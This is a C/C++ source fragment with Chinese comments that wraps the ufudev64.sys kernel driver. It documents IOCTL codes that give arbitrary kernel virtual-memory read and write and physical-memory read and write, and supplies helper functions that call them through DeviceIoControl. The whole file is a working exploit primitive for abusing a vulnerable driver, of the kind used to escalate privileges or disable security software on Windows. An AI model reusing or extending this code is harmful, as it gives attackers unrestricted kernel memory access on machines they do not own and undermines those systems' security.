// ufudev64.sys (\Device\UFU) 内核内存读写接口
// 0x8010204E: OUT_DIRECT 任意内核虚拟地址读 (buf+8=VA, buf+0x10=len)
// 0x80102051: IN_DIRECT  任意内核虚拟地址写 (buf+0=VA, buf+0x10=len, buf+0x14=data)
// 0x80102048: BUFFERED   VA -> PA       (buf+8=VA, 输出 buf+0=PA)
// 0x80102062: OUT_DIRECT 物理内存读     (buf+8=phys32, buf+0x10=len)
// 0x80102069: IN_DIRECT  物理内存写     (buf+0=phys32, buf+8=data, 固定 0x1024 字节)

#define UFU_IOCTL_READ_VA   0x8010204E
#define UFU_IOCTL_WRITE_VA  0x80102051
#define UFU_IOCTL_GET_PA    0x80102048
#define UFU_IOCTL_READ_PA   0x80102062
#define UFU_IOCTL_WRITE_PA  0x80102069

#define UFU_PA_MAX          0x1024
#define UFU_VA_WRITE_HDR    0x14
#define UFU_PA_WRITE_HDR    8

// 打开 UFU 设备，重试3次
__forceinline BOOL CorOpenDevice(HANDLE* hDev) {
    for (INT i = 0; i < 3; i++) {
        *hDev = CreateFileA("\\\\.\\UFU", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (*hDev != INVALID_HANDLE_VALUE) return TRUE;
        Sleep(500);
    }
    return FALSE;
}

// 关闭 UFU 设备句柄
__forceinline VOID CorCloseDevice(HANDLE* hDev) {
    if (*hDev != INVALID_HANDLE_VALUE) {
        CloseHandle(*hDev);
        *hDev = INVALID_HANDLE_VALUE;
    }
}

// 虚拟地址转物理地址
__forceinline BOOL CorGetPA(HANDLE h, UINT64 va, UINT64* pa) {
    BYTE buf[20] = { 0 };
    *(UINT64*)(buf + 8) = va;
    DWORD ret;
    if (!DeviceIoControl(h, UFU_IOCTL_GET_PA, buf, sizeof(buf), buf, sizeof(buf), &ret, nullptr)) return FALSE;
    *pa = *(UINT64*)buf;
    return TRUE;
}

// 读取物理内存（物理地址仅低32位有效）
__forceinline BOOL CorReadPA(HANDLE h, UINT64 pa, VOID* buf, UINT32 sz) {
    if (!pa || !buf || !sz) return FALSE;
    BYTE req[20] = { 0 };
    *(UINT32*)(req + 8) = (UINT32)pa;
    *(UINT32*)(req + 0x10) = sz;
    DWORD ret;
    if (!DeviceIoControl(h, UFU_IOCTL_READ_PA, req, sizeof(req), buf, sz, &ret, nullptr)) return FALSE;
    return TRUE;
}

// 写入物理内存（物理地址仅低32位有效；驱动固定写入 0x1024 字节，超出 sz 部分为0）
__forceinline BOOL CorWritePA(HANDLE h, UINT64 pa, VOID* buf, UINT32 sz) {
    if (!pa || !buf || !sz || sz > UFU_PA_MAX) return FALSE;
    BYTE* req = (BYTE*)LocalAlloc(LPTR, UFU_PA_WRITE_HDR + UFU_PA_MAX);
    if (!req) return FALSE;
    *(UINT32*)req = (UINT32)pa;
    __movsb(req + UFU_PA_WRITE_HDR, (PBYTE)buf, sz);
    DWORD ret;
    BOOL ok = DeviceIoControl(h, UFU_IOCTL_WRITE_PA, req, UFU_PA_WRITE_HDR + UFU_PA_MAX, nullptr, 0, &ret, nullptr) != FALSE;
    LocalFree(req);
    return ok;
}

// 读取虚拟地址（直接内核虚拟地址读，不截断）
__forceinline BOOL CorReadVA(HANDLE h, UINT64 va, VOID* buf, UINT32 sz) {
    if (!va || !buf || !sz) return FALSE;
    BYTE req[20] = { 0 };
    *(UINT64*)(req + 8) = va;
    *(UINT32*)(req + 0x10) = sz;
    DWORD ret;
    if (!DeviceIoControl(h, UFU_IOCTL_READ_VA, req, sizeof(req), buf, sz, &ret, nullptr)) return FALSE;
    return TRUE;
}

// 写入虚拟地址（直接内核虚拟地址写，不截断）
__forceinline BOOL CorWriteVA(HANDLE h, UINT64 va, VOID* buf, UINT32 sz) {
    if (!va || !buf || !sz || sz > 0x10000000) return FALSE;
    UINT32 reqSz = UFU_VA_WRITE_HDR + sz;
    BYTE* req = (BYTE*)LocalAlloc(LPTR, reqSz);
    if (!req) return FALSE;
    *(UINT64*)req = va;
    *(UINT32*)(req + 0x10) = sz;
    __movsb(req + UFU_VA_WRITE_HDR, (PBYTE)buf, sz);
    DWORD ret;
    BOOL ok = DeviceIoControl(h, UFU_IOCTL_WRITE_VA, req, reqSz, nullptr, 0, &ret, nullptr) != FALSE;
    LocalFree(req);
    return ok;
}

// 读取内核8字节
__declspec(noinline) BOOL CorRead64(HANDLE h, UINT64 addr, DWORD64* val) {
    return CorReadVA(h, addr, val, 8);
}

// 写入内核8字节
__declspec(noinline) BOOL CorWrite64(HANDLE h, UINT64 addr, DWORD64 val) {
    return CorWriteVA(h, addr, &val, 8);
}